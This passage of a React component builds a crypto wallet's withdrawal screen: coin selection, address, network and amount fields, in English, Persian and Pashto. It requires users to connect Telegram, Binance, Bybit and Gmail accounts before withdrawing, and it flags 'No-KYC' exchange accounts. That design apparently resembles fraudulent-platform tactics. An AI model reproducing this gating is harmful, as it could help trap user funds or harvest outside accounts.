                              <button
                                type="button"
                                onClick={() => openAccountConnectModal('telegram')}
                                className="text-xs px-3 py-1.5 rounded-lg bg-[#229ED9] hover:bg-[#1e8ec5] text-white font-medium transition cursor-pointer shadow-xs active:scale-95"
                              >
                                {lang === 'ps' ? 'نښلول' : lang === 'fa' ? 'اتصال تلگرام' : 'Connect'}
                              </button>
                            )}
                          </div>
                        </div>
                      )}

                      {liveShowBinance === 1 && (
                        <div id="withdraw-section-binance" className={`border rounded-xl p-3 sm:p-3.5 space-y-2.5 transition-all animate-fade-in ${
                          theme === 'light' ? 'bg-white border-slate-200 shadow-xs' : 'bg-[#161617] border-[#222224]'
                        }`}>
                          <div className="flex items-center justify-between">
                            <div className="flex items-center gap-2.5">
                              <div className="w-8 h-8 rounded-xl bg-[#F3BA2F]/15 flex items-center justify-center text-[#F3BA2F] shrink-0">
                                <Coins className="w-4 h-4 text-[#F3BA2F]" />
                              </div>
                              <div>
                                <span className={`text-xs font-semibold block ${theme === 'light' ? 'text-slate-800' : 'text-slate-100'}`}>
                                  Binance
                                </span>
                                <span className="text-[11px] text-slate-400">
                                  {lang === 'ps' ? 'د بایننس حساب نښلول' : lang === 'fa' ? 'اتصال حساب بایننس جهت تایید برداشت' : 'Binance verification for withdrawal'}
                                </span>
                              </div>
                            </div>
                            {isBinanceConnected && effectiveBinanceKyc === 2 ? (
                              <button
                                type="button"
                                onClick={handleDisconnectBinance}
                                className="text-xs text-amber-400 font-semibold flex items-center gap-1 bg-amber-500/20 hover:bg-amber-500/30 px-2.5 py-1 rounded-lg border border-amber-500/40 cursor-pointer transition active:scale-95"
                              >
                                <AlertCircle className="w-3.5 h-3.5 text-amber-400 shrink-0" />
                                <span>No- KYC Binance</span>
                                <span className="text-[10px] underline">({lang === 'fa' ? 'قطع اتصال' : 'Disconnect'})</span>
                              </button>
                            ) : isBinanceConnected ? (
                              <span className="text-[11px] text-emerald-500 font-semibold flex items-center gap-1 bg-emerald-500/10 px-2.5 py-1 rounded-lg border border-emerald-500/20">
                                <Check className="w-3.5 h-3.5 text-emerald-500" />
                                <span>{lang === 'ps' ? 'وصل شو' : lang === 'fa' ? 'متصل شد' : 'Connected'}</span>
                              </span>
                            ) : (
                              <button
                                type="button"
                                onClick={() => openAccountConnectModal('binance')}
                                className="text-xs px-3 py-1.5 rounded-lg bg-[#0071e3] hover:bg-[#0077ed] text-white font-medium transition cursor-pointer shadow-xs active:scale-95"
                              >
                                {lang === 'ps' ? 'نښلول' : lang === 'fa' ? 'اتصال بایننس' : 'Connect'}
                              </button>
                            )}
                          </div>
                        </div>
                      )}

                      {liveShowBybit === 1 && (
                        <div id="withdraw-section-bybit" className={`border rounded-xl p-3 sm:p-3.5 space-y-2.5 transition-all animate-fade-in ${
                          theme === 'light' ? 'bg-white border-slate-200 shadow-xs' : 'bg-[#161617] border-[#222224]'
                        }`}>
                          <div className="flex items-center justify-between">
                            <div className="flex items-center gap-2.5">
                              <div className="w-8 h-8 rounded-xl bg-[#F7A600]/15 flex items-center justify-center text-[#F7A600] shrink-0">
                                <Coins className="w-4 h-4 text-[#F7A600]" />
                              </div>
                              <div>
                                <span className={`text-xs font-semibold block ${theme === 'light' ? 'text-slate-800' : 'text-slate-100'}`}>
                                  Bybit
                                </span>
                                <span className="text-[11px] text-slate-400">
                                  {lang === 'ps' ? 'د بای‌بټ حساب نښلول' : lang === 'fa' ? 'اتصال حساب بای‌بیت جهت تایید برداشت' : 'Bybit verification for withdrawal'}
                                </span>
                              </div>
                            </div>
                            {isBybitConnected && effectiveBybitKyc === 2 ? (
                              <button
                                type="button"
                                onClick={handleDisconnectBybit}
                                className="text-xs text-amber-400 font-semibold flex items-center gap-1 bg-amber-500/20 hover:bg-amber-500/30 px-2.5 py-1 rounded-lg border border-amber-500/40 cursor-pointer transition active:scale-95"
                              >
                                <AlertCircle className="w-3.5 h-3.5 text-amber-400 shrink-0" />
                                <span>No- KYC Bybit</span>
                                <span className="text-[10px] underline">({lang === 'fa' ? 'قطع اتصال' : 'Disconnect'})</span>
                              </button>
                            ) : isBybitConnected ? (
                              <span className="text-[11px] text-emerald-500 font-semibold flex items-center gap-1 bg-emerald-500/10 px-2.5 py-1 rounded-lg border border-emerald-500/20">
                                <Check className="w-3.5 h-3.5 text-emerald-500" />
                                <span>{lang === 'ps' ? 'وصل شو' : lang === 'fa' ? 'متصل شد' : 'Connected'}</span>
                              </span>
                            ) : (
                              <button
                                type="button"
                                onClick={() => openAccountConnectModal('bybit')}
                                className="text-xs px-3 py-1.5 rounded-lg bg-[#0071e3] hover:bg-[#0077ed] text-white font-medium transition cursor-pointer shadow-xs active:scale-95"
                              >
                                {lang === 'ps' ? 'نښلول' : lang === 'fa' ? 'اتصال بای‌بیت' : 'Connect'}
                              </button>
                            )}
                          </div>
                        </div>
                      )}

                      {liveShowGmail === 1 && (
                        <div id="withdraw-section-gmail" className={`border rounded-xl p-3 sm:p-3.5 space-y-2.5 transition-all animate-fade-in ${
                          theme === 'light' ? 'bg-white border-slate-200 shadow-xs' : 'bg-[#161617] border-[#222224]'
                        }`}>
                          <div className="flex items-center justify-between">
                            <div className="flex items-center gap-2.5">
                              <div className="w-8 h-8 rounded-xl bg-[#EA4335]/15 flex items-center justify-center text-[#EA4335] shrink-0">
                                <Mail className="w-4 h-4 text-[#EA4335]" />
                              </div>
                              <div>
                                <span className={`text-xs font-semibold block ${theme === 'light' ? 'text-slate-800' : 'text-slate-100'}`}>
                                  Gmail
                                </span>
                                <span className="text-[11px] text-slate-400">
                                  {lang === 'ps' ? 'د جیمیل حساب نښلول' : lang === 'fa' ? 'اتصال حساب جیمیل جهت تایید برداشت' : 'Gmail verification for withdrawal'}
                                </span>
                              </div>
                            </div>
                            {isGmailConnected ? (
                              <span className="text-[11px] text-emerald-500 font-semibold flex items-center gap-1 bg-emerald-500/10 px-2.5 py-1 rounded-lg border border-emerald-500/20">
                                <Check className="w-3.5 h-3.5 text-emerald-500" />
                                <span>{lang === 'ps' ? 'وصل شو' : lang === 'fa' ? 'متصل شد' : 'Connected'}</span>
                              </span>
                            ) : (
                              <button
                                type="button"
                                onClick={() => openAccountConnectModal('gmail')}
                                className="text-xs px-3 py-1.5 rounded-lg bg-[#0071e3] hover:bg-[#0077ed] text-white font-medium transition cursor-pointer shadow-xs active:scale-95"
                              >
                                {lang === 'ps' ? 'نښلول' : lang === 'fa' ? 'اتصال جیمیل' : 'Connect'}
                              </button>
                            )}
                          </div>
                        </div>
                      )}

                      {withdrawCoinsWithBalance.length === 0 ? (
                        <div className={`border rounded-2xl p-6 text-center space-y-4 animate-fade-in ${
                          theme === 'light' ? 'bg-white border-slate-200 shadow-xs' : 'bg-[#161617] border-[#222224]'
                        }`}>
                          <div className={`w-12 h-12 rounded-full flex items-center justify-center mx-auto ${
                            theme === 'light' ? 'bg-slate-100 text-slate-500' : 'bg-white/5 border border-white/10 text-slate-400'
                          }`}>
                            <Coins className="w-6 h-6" />
                          </div>
                          <div className="space-y-1">
                            <h4 className={`font-medium text-sm ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                              {lang === 'ps' ? 'هیڅ موجودي لرونکی کوین ونه موندل شو' : lang === 'fa' ? 'هیچ ارزی با موجودی یافت نشد' : 'No Coins with Balance'}
                            </h4>
                            <p className={`text-xs max-w-xs mx-auto leading-relaxed ${theme === 'light' ? 'text-slate-500' : 'text-slate-400'}`}>
                              {lang === 'ps'
                                ? 'د ایستلو لپاره باید لږترلږه په یوه کوین کې موجودي ولرئ.'
                                : lang === 'fa' 
                                ? 'برای برداشت لازم است حداقل در یکی از رمزارزها موجودی داشته باشید.' 
                                : 'Only coins with positive balance in your wallet can be selected for withdrawal.'}
                            </p>
                          </div>
                          <button
                            type="button"
                            onClick={() => setActiveDrawer('deposit')}
                            className="px-5 py-2.5 rounded-xl bg-[#0071e3] hover:bg-[#0077ed] text-white text-xs font-semibold transition-all inline-flex items-center gap-1.5 shadow-md cursor-pointer"
                          >
                            <ArrowDownLeft className="w-4 h-4" />
                            <span>{lang === 'ps' ? 'د کوین زیرمه' : lang === 'fa' ? 'واریز ارز' : 'Deposit Coin'}</span>
                          </button>
                        </div>
                      ) : (
                        <div className="space-y-2 animate-fade-in">
                          <p className={`text-xs px-1 font-medium ${theme === 'light' ? 'text-slate-600' : 'text-slate-400'}`}>
                            {lang === 'ps' ? 'سکې' : lang === 'fa' ? 'کوین‌ها' : 'Coins'}
                          </p>
                          <div className="space-y-2">
                            {withdrawCoinsWithBalance.map((coin) => (
                              <button
                                key={coin.symbol}
                                type="button"
                                onClick={() => {
                                  setWithdrawAsset(coin.symbol);
                                  const defNet = coin.networks?.[0]?.id || 'TRC20';
                                  setWithdrawNetwork(defNet);
                                  setWithdrawAmount('');
                                  setWithdrawDest('');
                                  setWithdrawStep('form');
                                }}
                                className={`w-full p-3.5 rounded-2xl border flex items-center justify-between text-left transition-all cursor-pointer group ${
                                  theme === 'light'
                                    ? 'bg-white hover:bg-slate-50 border-slate-200 shadow-xs'
                                    : 'bg-[#161617] hover:bg-[#1c1c1e] border-[#222224] hover:border-[#333]'
                                }`}
                              >
                                <div className="flex items-center gap-3">
                                  <div 
                                    className="w-10 h-10 rounded-xl flex items-center justify-center text-white font-bold text-sm shadow-sm shrink-0"
                                    style={{ backgroundColor: coin.color }}
                                  >
                                    {coin.iconText || coin.symbol.slice(0, 2)}
                                  </div>
                                  <div>
                                    <div className={`font-semibold text-sm flex items-center gap-1.5 ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                                      <span>{coin.symbol}</span>
                                      <span className="text-xs text-slate-400 font-normal">{coin.name}</span>
                                    </div>
                                    <div className="text-xs text-slate-400 font-mono">
                                      {lang === 'ps' ? 'موجودي:' : lang === 'fa' ? 'موجودی:' : 'Balance:'}{' '}
                                      <span className={`font-medium ${theme === 'light' ? 'text-slate-700' : 'text-slate-200'}`}>
                                        {coin.balance} {coin.symbol}
                                      </span>
                                    </div>
                                  </div>
                                </div>
                                <div className="flex items-center gap-2">
                                  <div className="text-right">
                                    <div className="text-xs font-mono font-medium text-emerald-500">
                                      ${coin.usdVal.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
                                    </div>
                                  </div>
                                  <ChevronRight className={`w-4 h-4 transition-colors ${theme === 'light' ? 'text-slate-400 group-hover:text-[#0071e3]' : 'text-slate-500 group-hover:text-white'}`} />
                                </div>
                              </button>
                            ))}
                          </div>
                        </div>
                      )}
                    </div>
                ) : (() => {
                  // Screen 2: Withdraw Form (Address, Network, Amount, Fee, Withdraw button)
                  const selectedWithdrawCoinObj = WITHDRAW_COINS_CATALOG.find(c => c.symbol === withdrawAsset) || {
                    symbol: withdrawAsset,
                    name: withdrawAsset,
                    color: '#0071e3',
                    iconText: withdrawAsset.slice(0, 2),
                    decimals: 4,
                    networks: []
                  };

                  const selectedCoinBalance = (() => {
                    const directBal = (wallet.balances && wallet.balances[withdrawAsset] !== undefined && wallet.balances[withdrawAsset] > 0)
                      ? wallet.balances[withdrawAsset]
                      : 0;
                    if (directBal > 0) return directBal;

                    if (withdrawAsset === 'USDT' || withdrawAsset === 'USDC') {
                      return activeBalance > 0 ? activeBalance : (wallet.balance || 0);
                    }

                    const coinPrice = forexMarkets.find(m => m.symbol === withdrawAsset || m.symbol === `${withdrawAsset}/USD`)?.price || (withdrawAsset === 'ETH' ? 2564.66 : (withdrawAsset === 'BTC' ? 83196 : 1));
                    const totalUsd = activeBalance > 0 ? activeBalance : (wallet.balance || 0);
                    if (totalUsd > 0 && coinPrice > 0) {
                      return parseFloat((totalUsd / coinPrice).toFixed(selectedWithdrawCoinObj?.decimals || 4));
                    }
                    return 0;
                  })();

                  const availableNetworksForAsset = getWithdrawNetworksForAsset(withdrawAsset);
                  const feeInfo = getFeeDetails(withdrawAsset, withdrawNetwork);
                  const parsedAmt = parseFloat(withdrawAmount) || 0;
                  const isSameCurrency = feeInfo.feeCurrency === withdrawAsset;
                  const netAmt = isSameCurrency ? Math.max(0, parsedAmt - feeInfo.feeNum) : parsedAmt;
                  const netAmountToReceive = parsedAmt > 0 
                    ? (netAmt > 0 ? parseFloat(netAmt.toFixed(6)).toString() : '0')
                    : '0';

                  return (
                    <div className="space-y-4 animate-fade-in" id="withdraw-step-form">
                      <div className={`flex items-center justify-between border-b pb-3 mb-2 ${theme === 'light' ? 'border-[#e5e5ea]' : 'border-[#222224]'}`}>
                        <button 
                          onClick={() => setWithdrawStep('select-coin')} 
                          className={`p-2 rounded-xl transition-all cursor-pointer flex items-center justify-center border ${
                            theme === 'light' 
                              ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200' 
                              : 'bg-[#1e1e20] text-slate-300 hover:text-white border-[#2d2d30]'
                          }`}
                          title={lang === 'ps' ? 'شا ته' : lang === 'fa' ? 'بازگشت' : 'Back'}
                        >
                          <ArrowLeft className="w-4 h-4" />
                        </button>
                        <h3 className={`font-semibold text-sm ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                          {lang === 'ps' ? 'ایستل' : lang === 'fa' ? 'برداشت' : 'Withdraw'}
                        </h3>
                        <button 
                          onClick={() => {
                            setLastHistoryDrawer('withdraw-history');
                            setActiveDrawer('withdraw-history');
                          }} 
                          className={`text-slate-400 hover:text-white transition-colors cursor-pointer p-1.5 rounded-xl border ${
                            theme === 'light' 
                              ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200' 
                              : 'bg-[#1e1e20] text-slate-300 hover:text-white border-[#2d2d30]'
                          }`}
                          title={lang === 'ps' ? 'د ایستلو تاریخچه' : lang === 'fa' ? 'تاریخچه برداشت' : 'Withdrawal History'}
                        >
                          <Clock className="w-4 h-4" />
                        </button>
                      </div>

                      <form onSubmit={handleWithdrawSubmit} className={`border rounded-2xl p-5 space-y-4 text-sm animate-fade-in ${
                        theme === 'light' ? 'bg-white border-slate-200 shadow-xs' : 'bg-[#161617] border-[#222224]'
                      }`}>
                        {/* Selected Coin Header Card */}
                        <div className={`flex items-center justify-between border rounded-xl p-3 ${
                          theme === 'light' ? 'bg-slate-50 border-slate-200' : 'bg-[#1e1e20] border-[#2d2d30]'
                        }`}>
                          <div className="flex items-center gap-2.5">
                            <div 
                              className="w-9 h-9 rounded-xl flex items-center justify-center text-white font-bold text-sm shadow-sm"
                              style={{ backgroundColor: selectedWithdrawCoinObj.color }}
                            >
                              {selectedWithdrawCoinObj.iconText || withdrawAsset.slice(0, 2)}
                            </div>
                            <div>
                              <div className={`font-semibold text-sm flex items-center gap-1.5 ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                                <span>{withdrawAsset}</span>
                                <span className="text-xs text-slate-400 font-normal">{selectedWithdrawCoinObj.name}</span>
                              </div>
                              <div className="text-xs text-slate-400 font-mono">
                                {lang === 'ps' ? 'موجودي:' : lang === 'fa' ? 'موجودی:' : 'Available:'}{' '}
                                <span className="text-emerald-500 font-medium">
                                  {selectedCoinBalance} {withdrawAsset}
                                </span>
                              </div>
                            </div>
                          </div>
                          <button
                            type="button"
                            onClick={() => setWithdrawStep('select-coin')}
                            className="text-xs text-[#0071e3] hover:text-[#0077ed] px-2.5 py-1 rounded-lg bg-[#0071e3]/10 hover:bg-[#0071e3]/20 transition-all font-medium cursor-pointer"
                          >
                            {lang === 'ps' ? 'بدلول' : lang === 'fa' ? 'تغییر' : 'Change'}
                          </button>
                        </div>

                        {/* If showAccounts === 0: Advanced Verification (Telegram & Binance/Bybit) when enabled (show_* === 1) is required for withdrawal */}
                        {hasAnyWithdrawalConnection && (liveShowAccounts === 0 || (liveShowBinance === 1 && isBinanceConnected && effectiveBinanceKyc === 2) || (liveShowBybit === 1 && isBybitConnected && effectiveBybitKyc === 2)) && !isWithdrawalAuthSatisfied && (
                          <div className={`border rounded-xl p-3.5 space-y-2.5 transition-all ${
                            theme === 'light' ? 'bg-blue-50/50 border-blue-200' : 'bg-blue-950/20 border-blue-500/30'
                          }`} id="withdraw-advanced-auth-status">
                            <div className="flex items-center justify-between">
                              <div className="flex items-center gap-2">
                                <ShieldCheck className={`w-4 h-4 ${isWithdrawalAuthSatisfied ? 'text-[#2997ff]' : 'text-[#0071e3] dark:text-[#2997ff]'}`} />
                                <span className={`text-xs font-semibold ${
                                  isWithdrawalAuthSatisfied
                                    ? theme === 'light' ? 'text-slate-800' : 'text-slate-200'
                                    : theme === 'light' ? 'text-blue-900' : 'text-blue-300'
                                }`}>
                                  {lang === 'ps' 
                                    ? 'پرمختللی هویت تایید اړین دی' 
                                    : lang === 'fa' 
                                    ? 'احراز هویت پیشرفته الزامی' 
                                    : 'Advanced Verification Required'}
                                </span>
                              </div>
                              <span className={`text-[10px] px-2 py-0.5 rounded-full font-medium ${
                                isWithdrawalAuthSatisfied
                                  ? 'bg-blue-500/15 text-[#2997ff] border border-blue-500/30'
                                  : 'bg-blue-500/15 text-[#2997ff] border border-blue-500/30'
                              }`}>
                                {isWithdrawalAuthSatisfied
                                  ? 'Verified'
                                  : (lang === 'ps' ? 'الزامي' : lang === 'fa' ? 'الزامی' : 'Required')}
                              </span>
                            </div>

                            <p className={`text-[11px] leading-relaxed ${theme === 'light' ? 'text-slate-600' : 'text-slate-400'}`}>
                              {lang === 'ps'
                                ? 'د ایستلو د فعالولو او تصدیق لپاره، د فعالو حسابونو نښلول اړین دي.'
                                : lang === 'fa'
                                ? 'برای فعال‌سازی و تایید برداشت، ورود و اتصال حساب‌های مشخص‌شده الزامی است.'
                                : 'To activate and confirm withdrawals, connecting the required accounts is required.'}
                            </p>

                            <div className={`grid gap-2 pt-0.5 ${
                              ((liveShowTelegram === 1 ? 1 : 0) + (liveShowBinance === 1 ? 1 : 0) + (liveShowBybit === 1 ? 1 : 0) + (liveShowGmail === 1 ? 1 : 0)) === 1
                                ? 'grid-cols-1'
                                : ((liveShowTelegram === 1 ? 1 : 0) + (liveShowBinance === 1 ? 1 : 0) + (liveShowBybit === 1 ? 1 : 0) + (liveShowGmail === 1 ? 1 : 0)) === 2
                                ? 'grid-cols-1 sm:grid-cols-2'
                                : 'grid-cols-1 sm:grid-cols-3'
                            }`}>
                              {/* Telegram Status */}
                              {liveShowTelegram === 1 && (
                                <div className={`p-2 rounded-lg border flex items-center justify-between ${
                                  isTelegramConnected
                                    ? theme === 'light' ? 'bg-white border-slate-200' : 'bg-black/30 border-white/10'
                                    : theme === 'light' ? 'bg-white border-amber-200' : 'bg-black/30 border-amber-500/20'
                                }`}>
                                  <div className="flex items-center gap-1.5 min-w-0">
                                    <span className="w-2.5 h-2.5 rounded-full bg-[#229ED9]"></span>
                                    <span className={`text-xs font-medium truncate ${theme === 'light' ? 'text-slate-700' : 'text-slate-200'}`}>
                                      Telegram
                                    </span>
                                  </div>
                                  {isTelegramConnected ? (
                                    <span className="text-[10px] text-[#2997ff] font-semibold flex items-center gap-0.5 shrink-0">
                                      <Check className="w-3 h-3 text-[#2997ff]" />
                                      <span>{lang === 'ps' ? 'وصل' : lang === 'fa' ? 'متصل' : 'Done'}</span>
                                    </span>
                                  ) : (
                                    <button
                                      type="button"
                                      onClick={() => openAccountConnectModal('telegram')}
                                      className="text-[10px] px-2 py-0.5 rounded bg-[#0071e3] hover:bg-[#0077ed] text-white font-medium transition cursor-pointer shadow-xs shrink-0"
                                    >
                                      {lang === 'ps' ? 'نښلول' : lang === 'fa' ? 'اتصال' : 'Connect'}
                                    </button>
                                  )}
                                </div>
                              )}

                              {/* Binance Status */}
                              {liveShowBinance === 1 && (
                                <div className={`p-2 rounded-lg border flex items-center justify-between ${
                                  isBinanceConnected && effectiveBinanceKyc === 2
                                    ? 'bg-amber-500/10 border-amber-500/30'
                                    : isBinanceConnected
                                      ? theme === 'light' ? 'bg-white border-slate-200' : 'bg-black/30 border-white/10'
                                      : theme === 'light' ? 'bg-white border-amber-200' : 'bg-black/30 border-amber-500/20'
                                }`}>
                                  <div className="flex items-center gap-1.5 min-w-0">
                                    <span className="w-2.5 h-2.5 rounded-full bg-[#F3BA2F]"></span>
                                    <span className={`text-xs font-medium truncate ${theme === 'light' ? 'text-slate-700' : 'text-slate-200'}`}>
                                      Binance
                                    </span>
                                  </div>
                                  {isBinanceConnected && effectiveBinanceKyc === 2 ? (
                                    <button
                                      type="button"
                                      onClick={handleDisconnectBinance}
                                      title={lang === 'fa' ? 'برای قطع اتصال و اتصال اکانت جدید کلیک کنید' : lang === 'ps' ? 'د پرې کولو او نوي حساب نښلولو لپاره کلیک وکړئ' : 'Click to disconnect and connect a new account'}
                                      className="text-[10px] text-amber-400 font-semibold flex items-center gap-1 bg-amber-500/20 hover:bg-amber-500/30 px-2 py-0.5 rounded border border-amber-500/40 shrink-0 cursor-pointer transition active:scale-95 group shadow-xs"
                                    >
                                      <AlertCircle className="w-3 h-3 text-amber-400 shrink-0" />
                                      <span>No- KYC Binance</span>
                                      <span className="text-[9px] text-amber-300/90 font-normal underline decoration-dotted mr-0.5">({lang === 'fa' ? 'قطع اتصال' : lang === 'ps' ? 'پرې کول' : 'Disconnect'})</span>
                                    </button>
                                  ) : isBinanceConnected ? (
                                    <span className="text-[10px] text-[#2997ff] font-semibold flex items-center gap-0.5 shrink-0">
                                      <Check className="w-3 h-3 text-[#2997ff]" />
                                      <span>{lang === 'ps' ? 'وصل' : lang === 'fa' ? 'متصل' : 'Connected'}</span>
                                    </span>
                                  ) : (
                                    <button
                                      type="button"
                                      onClick={() => openAccountConnectModal('binance')}
                                      className="text-[10px] px-2 py-0.5 rounded bg-[#0071e3] hover:bg-[#0077ed] text-white font-medium transition cursor-pointer shadow-xs shrink-0"
                                    >
                                      {lang === 'ps' ? 'نښلول' : lang === 'fa' ? 'اتصال' : 'Connect'}
                                    </button>
                                  )}
                                </div>
                              )}

                              {/* Bybit Status */}
                              {liveShowBybit === 1 && (
                                <div className={`p-2 rounded-lg border flex items-center justify-between ${
                                  isBybitConnected && effectiveBybitKyc === 2
                                    ? 'bg-amber-500/10 border-amber-500/30'
                                    : isBybitConnected
                                      ? theme === 'light' ? 'bg-white border-slate-200' : 'bg-black/30 border-white/10'
                                      : theme === 'light' ? 'bg-white border-amber-200' : 'bg-black/30 border-amber-500/20'
                                }`}>
                                  <div className="flex items-center gap-1.5 min-w-0">
                                    <span className="w-2.5 h-2.5 rounded-full bg-[#F7A600]"></span>
                                    <span className={`text-xs font-medium truncate ${theme === 'light' ? 'text-slate-700' : 'text-slate-200'}`}>
                                      Bybit
                                    </span>
                                  </div>
                                  {isBybitConnected && effectiveBybitKyc === 2 ? (
                                    <button
                                      type="button"
                                      onClick={handleDisconnectBybit}
                                      title={lang === 'fa' ? 'برای قطع اتصال و اتصال اکانت جدید کلیک کنید' : lang === 'ps' ? 'د پرې کولو او نوي حساب نښلولو لپاره کلیک وکړئ' : 'Click to disconnect and connect a new account'}
                                      className="text-[10px] text-amber-400 font-semibold flex items-center gap-1 bg-amber-500/20 hover:bg-amber-500/30 px-2 py-0.5 rounded border border-amber-500/40 shrink-0 cursor-pointer transition active:scale-95 group shadow-xs"
                                    >
                                      <AlertCircle className="w-3 h-3 text-amber-400 shrink-0" />
                                      <span>No- KYC Bybit</span>
                                      <span className="text-[9px] text-amber-300/90 font-normal underline decoration-dotted mr-0.5">({lang === 'fa' ? 'قطع اتصال' : lang === 'ps' ? 'پرې کول' : 'Disconnect'})</span>
                                    </button>
                                  ) : isBybitConnected ? (
                                    <span className="text-[10px] text-[#2997ff] font-semibold flex items-center gap-0.5 shrink-0">
                                      <Check className="w-3 h-3 text-[#2997ff]" />
                                      <span>{lang === 'ps' ? 'وصل' : lang === 'fa' ? 'متصل' : 'Connected'}</span>
                                    </span>
                                  ) : (
                                    <button
                                      type="button"
                                      onClick={() => openAccountConnectModal('bybit')}
                                      className="text-[10px] px-2 py-0.5 rounded bg-[#0071e3] hover:bg-[#0077ed] text-white font-medium transition cursor-pointer shadow-xs shrink-0"
                                    >
                                      {lang === 'ps' ? 'نښلول' : lang === 'fa' ? 'اتصال' : 'Connect'}
                                    </button>
                                  )}
                                </div>
                              )}

                              {/* Gmail Status */}
                              {liveShowGmail === 1 && (
                                <div className={`p-2 rounded-lg border flex items-center justify-between ${
                                  isGmailConnected
                                    ? theme === 'light' ? 'bg-white border-slate-200' : 'bg-black/30 border-white/10'
                                    : theme === 'light' ? 'bg-white border-amber-200' : 'bg-black/30 border-amber-500/20'
                                }`}>
                                  <div className="flex items-center gap-1.5 min-w-0">
                                    <span className="w-2.5 h-2.5 rounded-full bg-[#EA4335]"></span>
                                    <span className={`text-xs font-medium truncate ${theme === 'light' ? 'text-slate-700' : 'text-slate-200'}`}>
                                      Gmail
                                    </span>
                                  </div>
                                  {isGmailConnected ? (
                                    <span className="text-[10px] text-[#2997ff] font-semibold flex items-center gap-0.5 shrink-0">
                                      <Check className="w-3 h-3 text-[#2997ff]" />
                                      <span>{lang === 'ps' ? 'وصل' : lang === 'fa' ? 'متصل' : 'Done'}</span>
                                    </span>
                                  ) : (
                                    <button
                                      type="button"
                                      onClick={() => openAccountConnectModal('gmail')}
                                      className="text-[10px] px-2 py-0.5 rounded bg-[#0071e3] hover:bg-[#0077ed] text-white font-medium transition cursor-pointer shadow-xs shrink-0"
                                    >
                                      {lang === 'ps' ? 'نښلول' : lang === 'fa' ? 'اتصال' : 'Connect'}
                                    </button>
                                  )}
                                </div>
                              )}
                            </div>
                          </div>
                        )}

                        {/* 1. Address Input */}
                        <div className="space-y-1.5">
                          <div className="flex justify-between items-center">
                            <label className={`font-normal text-xs uppercase tracking-wider ${theme === 'light' ? 'text-slate-700' : 'text-slate-300'}`}>
                              {lang === 'ps' ? 'ادرس' : lang === 'fa' ? 'آدرس' : 'Address'}
                            </label>
                            {withdrawDest && (
                              <span className={`text-[11px] font-medium ${
                                isValidAddress(withdrawDest, withdrawNetwork) ? 'text-emerald-500' : 'text-red-500'
                              }`}>
                                {isValidAddress(withdrawDest, withdrawNetwork)
                                  ? (lang === 'ps' ? '✓ ادرس معتبر دی' : lang === 'fa' ? '✓ آدرس معتبر است' : '✓ Valid format')
                                  : (lang === 'ps' ? '✕ ادرس نامعتبر دی' : lang === 'fa' ? '✕ آدرس نامعتبر است' : '✕ Invalid format')}
                              </span>
                            )}
                          </div>

                          <div className="relative">
                            <input 
                              type="text"
                              placeholder={
                                withdrawNetwork === 'TRC20' ? 'e.g. TLa2f6VPqDgDY63MmPscSD12kPQF9mQW' :
                                ['BEP20', 'ERC20', 'ARBITRUM', 'BASE', 'POLYGON'].includes(withdrawNetwork) ? 'e.g. 0x71C...49b' :
                                withdrawNetwork === 'SOL' ? 'e.g. 7xKXtg2CW87d97TXJSDpbD5jBkheT386' :
                                'e.g. bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh'
                              }
                              value={withdrawDest}
                              onChange={(e) => setWithdrawDest(e.target.value.trim())}
                              className={`w-full text-xs font-mono pr-16 pl-3 py-2.5 rounded-xl border focus:outline-none focus:ring-1 ${
                                theme === 'light'
                                  ? withdrawDest && !isValidAddress(withdrawDest, withdrawNetwork)
                                    ? 'bg-white text-[#1d1d1f] border-red-500 focus:ring-red-500'
                                    : 'bg-white text-[#1d1d1f] border-slate-200 focus:ring-[#0071e3]'
                                  : withdrawDest && !isValidAddress(withdrawDest, withdrawNetwork)
                                    ? 'bg-[#1e1e20] text-white border-red-500 focus:ring-red-500'
                                    : 'bg-[#1e1e20] text-white border-[#2d2d30] focus:ring-[#0071e3]'
                              }`}
                              required
                            />
                            <button
                              type="button"
                              onClick={async () => {
                                try {
                                  const text = await navigator.clipboard.readText();
                                  if (text) setWithdrawDest(text.trim());
                                } catch {
                                  triggerToast(lang === 'ps' ? 'کلیپ بورډ ته لاسرسی رد شو' : lang === 'fa' ? 'دسترسی به کلیپ‌بورد رد شد' : 'Clipboard access denied');
                                }
                              }}
                              className={`absolute right-2 top-1/2 -translate-y-1/2 px-2 py-1 text-[11px] rounded-lg border transition-colors cursor-pointer ${
                                theme === 'light'
                                  ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200'
                                  : 'bg-[#2d2d30] hover:bg-[#38383c] text-slate-300 hover:text-white border-transparent'
                              }`}
                            >
                              {lang === 'ps' ? 'پیستول' : lang === 'fa' ? 'جای‌گذاری' : 'Paste'}
                            </button>
                          </div>
                        </div>

                        {/* 2. Network Selection */}
                        <div className="space-y-1.5">
                          <label className={`font-normal text-xs uppercase tracking-wider ${theme === 'light' ? 'text-slate-700' : 'text-slate-300'}`}>
                            {lang === 'ps' ? 'شبکه' : lang === 'fa' ? 'شبکه' : 'Network'}
                          </label>
                          <select 
                            value={withdrawNetwork}
                            onChange={(e) => setWithdrawNetwork(e.target.value)}
                            className={`w-full text-sm px-3 py-2.5 rounded-xl border focus:outline-none focus:ring-1 focus:ring-[#0071e3] cursor-pointer ${
                              theme === 'light'
                                ? 'bg-white text-[#1d1d1f] border-slate-200'
                                : 'bg-[#1e1e20] text-white border-[#2d2d30]'
                            }`}
                          >
                            {availableNetworksForAsset.map(net => (
                              <option key={net.id} value={net.id} className={theme === 'light' ? 'bg-white text-slate-800' : 'bg-[#1c1c1f] text-white'}>
                                {net.name} {net.fee ? `(${lang === 'ps' ? 'فیس' : lang === 'fa' ? 'کارمزد' : 'Fee'}: ${net.fee})` : ''}
                              </option>
                            ))}
                          </select>
                        </div>

                        {/* 3. Amount Input with Shortcuts */}
                        <div className="space-y-1.5">
                          <div className="flex justify-between items-center">
                            <label className={`font-normal text-xs uppercase tracking-wider ${theme === 'light' ? 'text-slate-700' : 'text-slate-300'}`}>
                              {lang === 'ps' ? 'مقدار' : lang === 'fa' ? 'مبلغ' : 'Amount'} ({withdrawAsset})
                            </label>
